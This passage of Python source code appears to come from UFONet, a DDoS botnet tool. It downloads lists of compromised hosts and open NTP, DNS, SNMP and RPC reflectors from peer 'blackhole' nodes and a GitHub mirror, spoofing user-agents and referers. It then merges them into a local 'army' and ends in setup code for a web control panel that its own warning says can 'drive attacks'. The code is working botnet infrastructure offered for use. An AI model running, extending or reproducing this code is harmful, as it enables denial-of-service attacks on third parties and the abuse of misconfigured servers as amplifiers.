            fz = open(self.aliens_file)
            aliens = fz.readlines()
            fz.close()
            for alien in troops:
                alien = alien.replace('\n','')
                if alien not in aliens:
                    aliens_ready.append(alien)
                else:
                    pass
            self.update_aliens(aliens_ready)
            os.remove('botnet/troops.txt') # remove troops .txt file
            droids_ready = []
            f = open('botnet/robots.txt')
            robots = f.readlines()
            f.close()
            fz = open(self.droids_file)
            droids = fz.readlines()
            fz.close()
            for droid in robots:
                droid = droid.replace('\n','')
                if droid not in droids:
                    droids_ready.append(droid)
                else:
                    pass
            self.update_droids(droids_ready)
            os.remove('botnet/robots.txt') # remove robots .txt file
            ucavs_ready = []
            f = open('botnet/drones.txt')
            drones = f.readlines()
            f.close()
            fz = open(self.ucavs_file)
            ucavs = fz.readlines()
            fz.close()
            for drone in drones:
                drone = drone.replace('\n','')
                if drone not in ucavs:
                    ucavs_ready.append(drone)
                else:
                    pass
            self.update_ucavs(ucavs_ready)
            os.remove('botnet/drones.txt') # remove drones .txt file
            rpcs_ready = []
            f = open('botnet/reflectors.txt')
            reflectors = f.readlines()
            f.close()
            fz = open(self.rpcs_file)
            rpcs = fz.readlines()
            fz.close()
            for reflector in reflectors:
                reflector = reflector.replace('\n','')
                if reflector not in rpcs:
                    rpcs_ready.append(reflector)
                else:
                    pass
            self.update_rpcs(rpcs_ready)
            os.remove('botnet/reflectors.txt') # remove reflectors .txt file
            dnss_ready = []
            f = open('botnet/crystals.txt')
            crystals = f.readlines()
            f.close()
            fz = open(self.dnss_file)
            dnss = fz.readlines()
            fz.close()
            for crystal in crystals:
                crystal = crystal.replace('\n','')
                if crystal not in dnss:
                    dnss_ready.append(crystal)
                else:
                    pass
            self.update_dnss(dnss_ready)
            os.remove('botnet/crystals.txt') # remove crystals .txt file
            ntps_ready = []
            f = open('botnet/warps.txt')
            warps = f.readlines()
            f.close()
            fz = open(self.ntps_file)
            ntps = fz.readlines()
            fz.close()
            for warp in warps:
                warp = warp.replace('\n','')
                if warp not in ntps:
                    ntps_ready.append(warp)
                else:
                    pass
            self.update_ntps(ntps_ready)
            os.remove('botnet/warps.txt') # remove warps .txt file
            snmps_ready = []
            f = open('botnet/bosons.txt')
            bosons = f.readlines()
            f.close()
            fz = open(self.snmps_file)
            snmps = fz.readlines()
            fz.close()
            for boson in bosons:
                boson = boson.replace('\n','')
                if boson not in snmps:
                    snmps_ready.append(boson)
                else:
                    pass
            self.update_snmps(snmps_ready)
            os.remove('botnet/bosons.txt') # remove bosons .txt file
            print("\n[Info] [AI] Botnet updated! -> ;-)")
            self.update_transferred_stats(self.trans_zombies) # update json file with transferred stats (blackhole)
            if not self.options.forceyes: # ask for update everything
                print('-'*25 + "\n")
                update_reply = input("[AI] You would also like to update other content: [News] [Missions] [Grid] [Board]... (Y/n)")
            else:
                update_reply = "Y"
            if update_reply == "n" or update_reply == "N":
                print("\n[AI] "+self.exit_msg+"\n")
                return
            else:
                try:
                    update_gui = self.update_gui_data() # update GUI data
                except:
                    print('-'*25 +"\n")
                    print("[Error] [AI] Something wrong downloading GUI content! -> [Aborting!]")
                    print('-'*25)
                    print("\n[AI] "+self.exit_msg+"\n")
                    return

    def downloading_nodes_list(self):
        # add your node to protect/share/distribute... [Zombies]
        from io import BytesIO
        self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
        headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
        n = open(self.globalnet_file, 'r')
        nodes = n.readlines()
        n.close()
        if not nodes:
            print("[AI] [Control] Not any [Nodes] present in your [Radar]... [Exiting!]\n")
            return
        globalnet_list = []
        if self.options.timeout: # set timeout
            try:
                timeout = int(self.options.timeout)
            except:
                timeout = 5
        else:
            timeout = 5
        if timeout < 1:
            timeout = 5 
        if self.options.proxy: # set proxy
            self.proxy_transport(self.options.proxy)
        globalnet_ip_list = [] # used to check for repetitions
        for m in nodes:
            m = m.replace('\n','')
            if self.globalnet_msg_sep in m:
                m = m.split(self.globalnet_msg_sep)
                enc_globalnet_owner = m[0] # owner
                enc_globalnet_comment = m[1] # comment
                enc_globalnet_warp = m[2] # warp
                enc_globalnet_ip = m[3] # extract IP
                self.decrypt(self.crypto_key, enc_globalnet_ip)
                if self.decryptedtext:
                    globalnet_ip = self.decryptedtext
                    if globalnet_ip not in globalnet_ip_list:
                        globalnet_ip_list.append(globalnet_ip)
                    else:
                        return
                self.decryptedtext = "" # clean decryptedtext buffer
                print("[AI] Trying [Radar] [Blackhole] [Node]:", globalnet_ip, "\n")
                if self.options.forcessl:
                    if self.options.proxy: # set proxy
                        self.proxy_transport(options.proxy)
                    try:
                        req = urllib.request.Request('https://'+globalnet_ip+'/ufonet/abductions.txt.gz', None, headers)
                        abductions_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        abductions_reply = ""
                    try:
                        req = urllib.request.Request('https://'+globalnet_ip+'/ufonet/troops.txt.gz', None, headers)
                        troops_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        troops_reply = ""
                    try:
                        req = urllib.request.Request('https://'+globalnet_ip+'/ufonet/robots.txt.gz', None, headers)
                        robots_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        robots_reply = ""
                    try:
                        req = urllib.request.Request('https://'+globalnet_ip+'/ufonet/drones.txt.gz', None, headers)
                        drones_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        drones_reply = ""
                    try:
                        req = urllib.request.Request('https://'+globalnet_ip+'/ufonet/reflectors.txt.gz', None, headers)
                        reflectors_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        reflectors_reply = ""
                    try:
                        req = urllib.request.Request('https://'+globalnet_ip+'/ufonet/crystals.txt.gz', None, headers)
                        crystals_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        crystals_reply = ""
                    try:
                        req = urllib.request.Request('https://'+globalnet_ip+'/ufonet/warps.txt.gz', None, headers)
                        warps_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        warps_reply = ""
                    try:
                        req = urllib.request.Request('https://'+globalnet_ip+'/ufonet/bosons.txt.gz', None, headers)
                        bosons_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        bosons_reply = ""
                else:
                    if self.options.proxy: # set proxy
                        self.proxy_transport(options.proxy)
                    try:
                        req = urllib.request.Request('http://'+globalnet_ip+'/ufonet/abductions.txt.gz', None, headers)
                        abductions_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        abductions_reply = ""
                    try:
                        req = urllib.request.Request('http://'+globalnet_ip+'/ufonet/troops.txt.gz', None, headers)
                        troops_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        troops_reply = ""
                    try:
                        req = urllib.request.Request('http://'+globalnet_ip+'/ufonet/robots.txt.gz', None, headers)
                        robots_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        robots_reply = ""
                    try:
                        req = urllib.request.Request('http://'+globalnet_ip+'/ufonet/drones.txt.gz', None, headers)
                        drones_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        drones_reply = ""
                    try:
                        req = urllib.request.Request('http://'+globalnet_ip+'/ufonet/reflectors.txt.gz', None, headers)
                        reflectors_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        reflectors_reply = ""
                    try:
                        req = urllib.request.Request('http://'+globalnet_ip+'/ufonet/crystals.txt.gz', None, headers)
                        crystals_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        crystals_reply = ""
                    try:
                        req = urllib.request.Request('http://'+globalnet_ip+'/ufonet/warps.txt.gz', None, headers)
                        warps_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        warps_reply = ""
                    try:
                        req = urllib.request.Request('http://'+globalnet_ip+'/ufonet/bosons.txt.gz', None, headers)
                        bosons_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read()
                    except:
                        bosons_reply = ""
            if abductions_reply == "" and troops_reply == "" and robots_reply == "" and drones_reply == "" and reflectors_reply == "" and crystals_reply == "" and warps_reply == "" and bosons_reply == "":
                print("[AI] [Radar] [Blackhole] [Node] Reply: [VORTEX FAILED!]\n")
                print("[AI] [Control] [Radar] [Blackhole] [Node] Action: [Removing!]")
                print('-'*12 + '\n')
            else:
                print("[AI] [Radar] [Blackhole] [Node] Reply: [VORTEX READY!] ;-)")
                print('-'*12)
                num_zombies = 0
                if abductions_reply:
                    f_in_abductions = gzip.open(BytesIO(abductions_reply), 'rb')
                    f_out_abductions = open('botnet/abductions.txt', 'wb')
                    f_out_abductions.write(f_in_abductions.read())
                    f_in_abductions.close()
                    f_out_abductions.close()
                    with open('botnet/abductions.txt') as f:
                        for _ in f:
                            num_zombies = num_zombies + 1
                print("\n[Info] [Radar] [Blackhole] Total [Zombies]: "+ str(num_zombies))
                num_robots = 0
                if robots_reply:
                    f_in_robots = gzip.open(BytesIO(robots_reply), 'rb')
                    f_out_robots = open('botnet/robots.txt', 'wb')
                    f_out_robots.write(f_in_robots.read())
                    f_in_robots.close()
                    f_out_robots.close()
                    with open('botnet/robots.txt') as f:
                        for _ in f:
                            num_robots = num_robots + 1
                print("[Info] [Radar] [Blackhole] Total [Droids] : "+ str(num_robots))
                num_aliens = 0
                if troops_reply:
                    f_in_troops = gzip.open(BytesIO(troops_reply), 'rb')
                    f_out_troops = open('botnet/troops.txt', 'wb')
                    f_out_troops.write(f_in_troops.read())
                    f_in_troops.close()
                    f_out_troops.close()
                    with open('botnet/troops.txt') as f:
                        for _ in f:
                            num_aliens = num_aliens + 1
                print("[Info] [Radar] [Blackhole] Total [Aliens] : "+ str(num_aliens))
                num_drones = 0
                if drones_reply:
                    f_in_drones = gzip.open(BytesIO(drones_reply), 'rb')
                    f_out_drones = open('botnet/drones.txt', 'wb')
                    f_out_drones.write(f_in_drones.read())
                    f_in_drones.close()
                    f_out_drones.close()
                    with open('botnet/drones.txt') as f:
                        for _ in f:
                            num_drones = num_drones + 1
                print("[Info] [Radar] [Blackhole] Total [UCAVs]  : "+ str(num_drones))
                num_reflectors = 0
                if reflectors_reply:
                    f_in_reflectors = gzip.open(BytesIO(reflectors_reply), 'rb')
                    f_out_reflectors = open('botnet/reflectors.txt', 'wb')
                    f_out_reflectors.write(f_in_reflectors.read())
                    f_in_reflectors.close()
                    f_out_reflectors.close()
                    with open('botnet/reflectors.txt') as f:
                        for _ in f:
                            num_reflectors = num_reflectors + 1
                print("[Info] [Radar] [Blackhole] Total [X-RPCs] : "+ str(num_reflectors))
                num_crystals = 1 # black magic!
                if crystals_reply:
                    f_in_crystals = gzip.open(BytesIO(crystals_reply), 'rb')
                    f_out_crystals = open('botnet/crystals.txt', 'wb')
                    f_out_crystals.write(f_in_crystals.read())
                    f_in_crystals.close()
                    f_out_crystals.close()
                    with open('botnet/crystals.txt') as f:
                        for _ in f:
                            num_crystals = num_crystals + 1
                print("[Info] [Radar] [Blackhole] Total [NTPs]   : "+ str(num_crystals))
                num_warps = 1 # black magic!
                if warps_reply:
                    f_in_warps = gzip.open(BytesIO(warps_reply), 'rb')
                    f_out_warps = open('botnet/warps.txt', 'wb')
                    f_out_warps.write(f_in_warps.read())
                    f_in_warps.close()
                    f_out_warps.close()
                    with open('botnet/warps.txt') as f:
                        for _ in f:
                            num_warps = num_warps + 1
                print("[Info] [Radar] [Blackhole] Total [DNSs]   : "+ str(num_warps))
                num_bosons = 0
                if bosons_reply:
                    f_in_bosons = gzip.open(BytesIO(bosons_reply), 'rb')
                    f_out_bosons = open('botnet/bosons.txt', 'wb')
                    f_out_bosons.write(f_in_bosons.read())
                    f_in_bosons.close()
                    f_out_bosons.close()
                    with open('botnet/bosons.txt') as f:
                        for _ in f:
                            num_bosons = num_bosons + 1
                print("[Info] [Radar] [Blackhole] Total [SNMPs]  : "+ str(num_bosons))
                print('-'*12 + '\n')
                zombies = self.extract_zombies()
                if not zombies:
                    return
                zombies_added = 0
                if os.path.isfile('botnet/abductions.txt'):
                    f = open('botnet/abductions.txt')
                    abductions = f.readlines()
                    abductions = [abduction.strip() for abduction in abductions]
                    f.close()
                    fz = open(self.zombies_file)
                    zombies = fz.readlines()
                    zombies = [zombie.strip() for zombie in zombies]
                    fz.close()
                    az = open('botnet/zombies.txt', 'a')
                    for abduction in abductions:
                        if abduction not in zombies:
                            zombies_added = zombies_added + 1
                            az.write(abduction+os.linesep)
                        else:
                            pass
                    az.close()
                    os.remove('botnet/abductions.txt') # remove abductions file
                print("[Info] [Radar] [Blackhole] Added [Zombies]: " + str(zombies_added))
                droids = self.extract_droids()
                if not droids:
                    return
                droids_added = 0
                if os.path.isfile('botnet/robots.txt'):
                    f = open('botnet/robots.txt')
                    robots = f.readlines()
                    robots = [robot.strip() for robot in robots]
                    f.close()
                    fz = open(self.droids_file)
                    droids = fz.readlines()
                    droids = [droid.strip() for droid in droids]
                    fz.close()
                    ad = open('botnet/droids.txt', 'a')
                    for robot in robots:
                        if robot not in droids:
                            droids_added = droids_added + 1
                            ad.write(robot+os.linesep)
                        else:
                            pass
                    ad.close()
                    os.remove('botnet/robots.txt') # remove robots file
                print("[Info] [Radar] [Blackhole] Added [Droids] : " + str(droids_added))
                aliens = self.extract_aliens()
                if not aliens:
                    return
                aliens_added = 0
                if os.path.isfile('botnet/troops.txt'):
                    f = open('botnet/troops.txt')
                    troops = f.readlines()
                    troops = [troop.strip() for troop in troops]
                    f.close()
                    fz = open(self.aliens_file)
                    aliens = fz.readlines()
                    aliens = [alien.strip() for alien in aliens]
                    fz.close()
                    at = open('botnet/aliens.txt', 'a')
                    for troop in troops:
                        if troop not in aliens:
                            aliens_added = aliens_added + 1
                            at.write(troop+os.linesep)
                        else:
                            pass
                    at.close()
                    os.remove('botnet/troops.txt') # remove troops file
                print("[Info] [Radar] [Blackhole] Added [Aliens] : " + str(aliens_added))
                ucavs = self.extract_ucavs()
                if not ucavs:
                    return
                ucavs_added = 0
                if os.path.isfile('botnet/drones.txt'):
                    f = open('botnet/drones.txt')
                    drones = f.readlines()
                    drones = [drone.strip() for drone in drones]
                    f.close()
                    fz = open(self.ucavs_file)
                    ucavs = fz.readlines()
                    ucavs = [ucav.strip() for ucav in ucavs]
                    fz.close()
                    au = open('botnet/ucavs.txt', 'a')
                    for drone in drones:
                        if drone not in ucavs:
                            ucavs_added = ucavs_added + 1
                            au.write(drone+os.linesep)
                        else:
                            pass
                    au.close()
                    os.remove('botnet/drones.txt') # remove ucavs file
                print("[Info] [Radar] [Blackhole] Added [UCAVs]  : " + str(ucavs_added))
                rpcs = self.extract_rpcs()
                if not rpcs:
                    return
                rpcs_added = 0
                if os.path.isfile('botnet/reflectors.txt'):
                    f = open('botnet/reflectors.txt')
                    reflectors = f.readlines()
                    reflectors = [reflector.strip() for reflector in reflectors]
                    f.close()
                    fz = open(self.rpcs_file)
                    rpcs = fz.readlines()
                    rpcs = [rpc.strip() for rpc in rpcs]
                    fz.close()
                    ar = open('botnet/rpcs.txt', 'a')
                    for reflector in reflectors:
                        if reflector not in rpcs:
                            rpcs_added = rpcs_added + 1
                            ar.write(reflector+os.linesep)
                        else:
                            pass
                    ar.close()
                    os.remove('botnet/reflectors.txt') # remove rpcs file
                print("[Info] [Radar] [Blackhole] Added [X-RPCs] : " + str(rpcs_added))
                ntps = self.extract_ntps()
                if not ntps:
                    return
                ntps_added = 0
                if os.path.isfile('botnet/crystals.txt'):
                    f = open('botnet/crystals.txt')
                    crystals = f.readlines()
                    crystals = [crystal.strip() for crystal in crystals]
                    f.close()
                    fz = open(self.ntps_file)
                    ntps = fz.readlines()
                    ntps = [ntp.strip() for ntp in ntps]
                    fz.close()
                    an = open('botnet/ntp.txt', 'a')
                    for crystal in crystals:
                        if crystal not in ntps:
                            ntps_added = ntps_added + 1
                            an.write(crystal+os.linesep)
                        else:
                            pass
                    an.close()
                    os.remove('botnet/crystals.txt') # remove crystals file
                print("[Info] [Radar] [Blackhole] Added [NTPs]   : " + str(ntps_added))
                dnss = self.extract_dnss()
                if not dnss:
                    return
                dnss_added = 0
                if os.path.isfile('botnet/warps.txt'):
                    f = open('botnet/warps.txt')
                    warps = f.readlines()
                    warps = [warp.strip() for warp in warps]
                    f.close()
                    fz = open(self.dnss_file)
                    dnss = fz.readlines()
                    dnss = [dns.strip() for dns in dnss]
                    fz.close()
                    ad = open('botnet/dns.txt', 'a')
                    for warp in warps:
                        if warp not in dnss:
                            dnss_added = dnss_added + 1
                            ad.write(warp+os.linesep)
                        else:
                            pass
                    ad.close()
                    os.remove('botnet/warps.txt') # remove warps file
                print("[Info] [Radar] [Blackhole] Added [DNSs]   : " + str(dnss_added))
                snmps = self.extract_snmps()
                if not snmps:
                    return
                snmps_added = 0
                if os.path.isfile('botnet/bosons.txt'):
                    f = open('botnet/bosons.txt')
                    bosons = f.readlines()
                    bosons = [boson.strip() for boson in bosons]
                    f.close()
                    fz = open(self.snmps_file)
                    snmps = fz.readlines()
                    snmps = [snmp.strip() for snmp in snmps]
                    fz.close()
                    asn = open('botnet/snmp.txt', 'a')
                    for boson in bosons:
                        if boson not in snmps:
                            snmps_added = snmps_added + 1
                            asn.write(boson+os.linesep)
                        else:
                            pass
                    asn.close()
                    os.remove('botnet/bosons.txt') # remove snmps file
                print("[Info] [Radar] [Blackhole] Added [SNMPs]  : " + str(snmps_added))
                print('-'*12 + '\n')
                if zombies_added == 0 and aliens_added == 0 and droids_added == 0 and ucavs_added == 0 and rpcs_added == 0 and ntps_added == 0 and dnss_added == 0 and snmps_added == 0: # not any zombie
                    print("[AI] [Control] [Radar] [Blackhole] [Node] These [Zombies] are already in your [Army] -> [Passing!]")
                    print('-'*12 + '\n')
                else:
                    total_zombies = zombies_added + aliens_added + droids_added + ucavs_added + rpcs_added + ntps_added + dnss_added + snmps_added
                    print("[Info] [AI] Congratulations!. Total [Zombies] added: " + str(total_zombies))
                    print('-'*12)
                    print("\n[Info] [AI] Botnet updated! -> ;-)\n")
                    self.update_transferred_stats(self.trans_zombies) # update json file with transferred stats (blackhole)
                    stream = str(enc_globalnet_owner)+self.globalnet_msg_sep+str(enc_globalnet_comment)+self.globalnet_msg_sep+str(enc_globalnet_warp)+self.globalnet_msg_sep+str(enc_globalnet_ip)
                    globalnet_list.append(stream+os.linesep)
                    print('='*22 + '\n')
        if globalnet_list is not None:
            f = open(self.globalnet_file, "w") # write to globalnet.txt
            for node in globalnet_list:
                f.write(node)
            f.close()

    def downloading_github_list(self): 
        # add your mirror to protect/share/distribute... [Zombies]
        try:
            print("[AI] Trying [Blackhole] [GitHub]: "+self.github_zombies+"\n")
            self.user_agent = random.choice(self.agents).strip() # shuffle user-agent
            headers = {'User-Agent' : self.user_agent, 'Referer' : self.referer} # set fake user-agent and referer
            if self.options.timeout: # set timeout
                try:
                    timeout = int(self.options.timeout)
                except:
                    timeout = 5
            else:
                timeout = 5
            if timeout < 1:
                timeout = 5 
            if self.options.proxy: # set proxy
                self.proxy_transport(self.options.proxy)
            try:
                req = urllib.request.Request(self.github_zombies+'zombies.txt', None, headers)
                zombies_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8')
            except:
                zombies_reply = ""
            try:
                req = urllib.request.Request(self.github_zombies+'aliens.txt', None, headers)
                aliens_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8')
            except:
                aliens_reply = ""
            try:
                req = urllib.request.Request(self.github_zombies+'dns.txt', None, headers)
                dns_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8')
            except:
                dns_reply = ""
            try:
                req = urllib.request.Request(self.github_zombies+'droids.txt', None, headers)
                droids_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8')
            except:
                droids_reply = ""
            try:
                req = urllib.request.Request(self.github_zombies+'rpcs.txt', None, headers)
                rpcs_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8')
            except:
                rpcs_reply = ""
            try:
                req = urllib.request.Request(self.github_zombies+'ucavs.txt', None, headers)
                ucavs_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8')
            except:
                ucavs_reply = ""
            try:
                req = urllib.request.Request(self.github_zombies+'ntp.txt', None, headers)
                ntp_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8')
            except:
                ntp_reply = ""
            try:
                req = urllib.request.Request(self.github_zombies+'snmp.txt', None, headers)
                snmp_reply = urllib.request.urlopen(req, context=self.ctx, timeout=timeout).read().decode('utf-8')
            except:
                snmp_reply = ""
            if zombies_reply == "" and aliens_reply == "" and dns_reply == "" and droids_reply == "" and rpcs_reply == "" and ucavs_reply == "" and ntp_reply == "" and snmp_reply == "":
                print("[AI] [Control] [Blackhole] [GitHub] Reply: [VORTEX FAILED!]")
                print('-'*12 + '\n')
                print("[Error] [AI] Unable to download list of [Zombies] from this [Blackhole] [GitHub] -> [Exiting!]\n")
                return
            f = open('botnet/abductions.txt', 'w') # zombies
            f.write(zombies_reply)
            f.close()
            f = open('botnet/troops.txt', 'w') # aliens
            f.write(aliens_reply)
            f.close()
            f = open('botnet/crystals.txt', 'w') # dns
            f.write(dns_reply)
            f.close()
            f = open('botnet/robots.txt', 'w')  # droids
            f.write(droids_reply)
            f.close()
            f = open('botnet/drones.txt', 'w') # ucavs
            f.write(ucavs_reply)
            f.close()
            f = open('botnet/reflectors.txt', 'w') # rpcs
            f.write(rpcs_reply)
            f.close()
            f = open('botnet/warps.txt', 'w') # ntp
            f.write(ntp_reply)
            f.close()
            f = open('botnet/bosons.txt', 'w') # snmp
            f.write(snmp_reply)
            f.close()
            print("[AI] [Control] [Blackhole] [GitHub] Reply: [VORTEX READY!] ;-)")
        except:
            print("[AI] [Control] [Blackhole] [GitHub] Reply: [VORTEX FAILED!]")
            print('-'*12 + '\n')
            print("[Error] [AI] Unable to download list of [Zombies] from this [Blackhole] [GitHub] -> [Exiting!]\n")
            return
        print('-'*12 + '\n')
        num_abductions = 0
        with open('botnet/abductions.txt') as f: # zombies
            for _ in f:
                num_abductions = num_abductions + 1
        print("[Info] Zombies: " + str(num_abductions))      
        num_troops = 0
        with open('botnet/troops.txt') as f: # aliens
            for _ in f:
                num_troops = num_troops + 1
        print("[Info] Aliens : " + str(num_troops))
        num_robots = 0
        with open('botnet/robots.txt') as f: # droids
            for _ in f:
                num_robots = num_robots + 1
        print("[Info] Droids : " + str(num_robots))
        num_drones = 0
        with open('botnet/drones.txt') as f: # ucavs
            for _ in f:
                num_drones = num_drones + 1
        print("[Info] UCAVs  : " + str(num_drones))
        num_reflectors = 0
        with open('botnet/reflectors.txt') as f: # rpcs
            for _ in f:
                num_reflectors = num_reflectors + 1
        print("[Info] X-RPCs : " + str(num_reflectors))
        num_crystals = 0
        with open('botnet/crystals.txt') as f: # dns
            for _ in f:
                num_crystals = num_crystals + 1
        print("[Info] DNSs   : " + str(num_crystals))
        num_warps = 0
        with open('botnet/warps.txt') as f: # ntp
            for _ in f:
                num_warps = num_warps + 1
        print("[Info] NTPs   : " + str(num_warps))
        num_bosons = 0
        with open('botnet/bosons.txt') as f: # snmp
            for _ in f:
                num_bosons = num_bosons + 1
        print("[Info] SNMPs  : " + str(num_bosons))
        total_zombies = num_abductions + num_troops + num_crystals + num_robots + num_drones + num_reflectors + num_warps + num_bosons
        print("\n[Info] [AI] Congratulations!. Total downloaded: " + str(total_zombies))
        print('-'*12)
        if not self.options.forceyes:
            update_reply = input("\n[AI] Do you want to merge ONLY the new 'troops' into your army? (Y/n)")
            print('-'*25)
        else:
            update_reply = "Y"
        if update_reply == "n" or update_reply == "N":
            os.remove('botnet/abductions.txt') # remove zombies/abductions file
            os.remove('botnet/troops.txt') # remove aliens/troops file
            os.remove('botnet/crystals.txt') # remove dns/crystals file
            os.remove('botnet/robots.txt') # remove droids/robots file
            os.remove('botnet/drones.txt') # remove ucavs/drones file
            os.remove('botnet/reflectors.txt') # remove rpcs/reflectors file
            os.remove('botnet/warps.txt') # remove ntp/warps file
            os.remove('botnet/bosons.txt') # remove snmp/bosons file
            print("\n[Info] [AI] [Control] Temporal list downloaded has been removed! -> [Exiting!]")
            print('-'*25)
            print("\n[AI] "+self.exit_msg+"\n")
        else:
            zombies_ready = []
            f = open('botnet/abductions.txt')
            abductions = f.readlines()
            f.close()
            fz = open(self.zombies_file)
            zombies = fz.readlines()
            fz.close()
            for abduction in abductions:
                abduction = abduction.replace('\n','') 
                if abduction not in zombies:
                    zombies_ready.append(abduction)
                else:
                    pass
            self.update_zombies(zombies_ready)
            os.remove('botnet/abductions.txt') # remove zombies/abductions file
            aliens_ready = []
            f = open('botnet/troops.txt')
            troops = f.readlines()
            f.close()
            fz = open(self.aliens_file)
            aliens = fz.readlines()
            fz.close()
            for alien in troops:
                alien = alien.replace('\n','')
                if alien not in aliens:
                    aliens_ready.append(alien)
                else:
                    pass
            self.update_aliens(aliens_ready)
            os.remove('botnet/troops.txt') # remove aliens/troops file
            dnss_ready = []
            f = open('botnet/crystals.txt')
            crystals = f.readlines()
            f.close()
            fz = open(self.dnss_file)
            dnss = fz.readlines()
            fz.close()
            for crystal in crystals:
                crystal = crystal.replace('\n','')
                if crystal not in dnss:
                    dnss_ready.append(crystal)
                else:
                    pass
            self.update_dnss(dnss_ready)
            os.remove('botnet/crystals.txt') # remove dns/crystals file
            droids_ready = []
            f = open('botnet/robots.txt')
            robots = f.readlines()
            f.close()
            fz = open(self.droids_file)
            droids = fz.readlines()
            fz.close()
            for droid in robots:
                droid = droid.replace('\n','')
                if droid not in droids:
                    droids_ready.append(droid)
                else:
                    pass
            self.update_droids(droids_ready)
            os.remove('botnet/robots.txt') # remove droids/robots file
            ucavs_ready = []
            f = open('botnet/drones.txt')
            drones = f.readlines()
            f.close()
            fz = open(self.ucavs_file)
            ucavs = fz.readlines()
            fz.close()
            for drone in drones:
                drone = drone.replace('\n','')
                if drone not in ucavs:
                    ucavs_ready.append(drone)
                else:
                    pass
            self.update_ucavs(ucavs_ready)
            os.remove('botnet/drones.txt') # remove UCAVs/drones file
            rpcs_ready = []
            f = open('botnet/reflectors.txt')
            reflectors = f.readlines()
            f.close()
            fz = open(self.rpcs_file)
            rpcs = fz.readlines()
            fz.close()
            for reflector in reflectors:
                reflector = reflector.replace('\n','')
                if reflector not in rpcs:
                    rpcs_ready.append(reflector)
                else:
                    pass
            self.update_rpcs(rpcs_ready)
            os.remove('botnet/reflectors.txt') # remove RPCs/reflectors file
            ntps_ready = []
            f = open('botnet/warps.txt')
            warps = f.readlines()
            f.close()
            fz = open(self.ntps_file)
            ntps = fz.readlines()
            fz.close()
            for warp in warps:
                warp = warp.replace('\n','')
                if warp not in ntps:
                    ntps_ready.append(warp)
                else:
                    pass
            self.update_ntps(ntps_ready)
            os.remove('botnet/warps.txt') # remove NTP/warps file
            snmps_ready = []
            f = open('botnet/bosons.txt')
            bosons = f.readlines()
            f.close()
            fz = open(self.snmps_file)
            snmps = fz.readlines()
            fz.close()
            for boson in bosons:
                boson = boson.replace('\n','')
                if boson not in snmps:
                    snmps_ready.append(boson)
                else:
                    pass
            self.update_snmps(snmps_ready)
            os.remove('botnet/bosons.txt') # remove SNMP/bosons file
            print("\n[Info] [AI] Botnet updated! -> ;-)")
            self.update_transferred_stats(self.trans_zombies) # update json file with transferred stats (blackhole)
            if not self.options.forceyes: # ask for update everything
                print('-'*25 + "\n")
                update_reply = input("[AI] You would also like to update other content: [News] [Missions] [Grid] [Board]... (Y/n)")
            else:
                update_reply = "Y"
            if update_reply == "n" or update_reply == "N":
                print("\n[AI] "+self.exit_msg+"\n")
                return
            else:
                try:
                    update_gui = self.update_gui_data() # update GUI data
                except:
                    print('-'*25 +"\n")
                    print("[Error] [AI] Something wrong downloading GUI content! -> [Aborting!]")
                    print('-'*25)
                    print("\n[AI] "+self.exit_msg+"\n")
                    return

    def uploading_github_list(self):
        print(" 0. Set a different URL (if required) for code repository sources:\n\n [current: "+self.github_zombies+"]\n")
        print(" 1. Test your 'zombies' to upload only those that really work (ex: ufonet --test-all).")
        print(" 2. Make a -PULL REQUEST- to the owner of the code repository.")
        print(" 3. Share your updates in the #UFONet 'motherships'...\n")
        print('='*22 + '\n')
        print("[AI] "+self.exit_msg+"\n")

    def create_web_interface(self):
        # launch webserver+gui
        from .webgui import ClientThread
        from .p2p.guard import RateLimiter
        import webbrowser
        port = 9999
        options = getattr(self, 'options', None)
        # Private by default: bind to loopback so the control panel (which can
        # run commands) is not reachable from the network unless the operator
        # opts in with --gui-host 0.0.0.0. Over I2P/Tor the hidden service still
        # fronts 127.0.0.1, so loopback does not break remote-via-onion use.
        host = (getattr(options, 'guihost', '') or '127.0.0.1')
        gui_token = (getattr(options, 'guitoken', '') or os.environ.get('UFONET_GUI_TOKEN') or '')
        gui_users = (getattr(options, 'guiusers', '') or os.environ.get('UFONET_GUI_USERS') or 'core/json/gui_users.json')
        gui_no_auth = bool(getattr(options, 'guinoauth', False))
        # make the users-file directory so first-run setup can create the file
        try:
            os.makedirs(os.path.dirname(gui_users) or '.', exist_ok=True)
        except OSError:
            pass
        gui_limiter = RateLimiter(limit=60, window=60.0)
        from .webguiauth import GuiAuth
        gui_auth = GuiAuth(users_file=gui_users, token=gui_token, no_auth=gui_no_auth)
        _exposed = host not in ('127.0.0.1', 'localhost', '::1')
        if gui_no_auth:
            print("[Warning] Web GUI running WITHOUT authentication (--gui-no-auth): anyone who can reach %s:%d can drive attacks." % (host, port))
        elif gui_auth.password_mode:
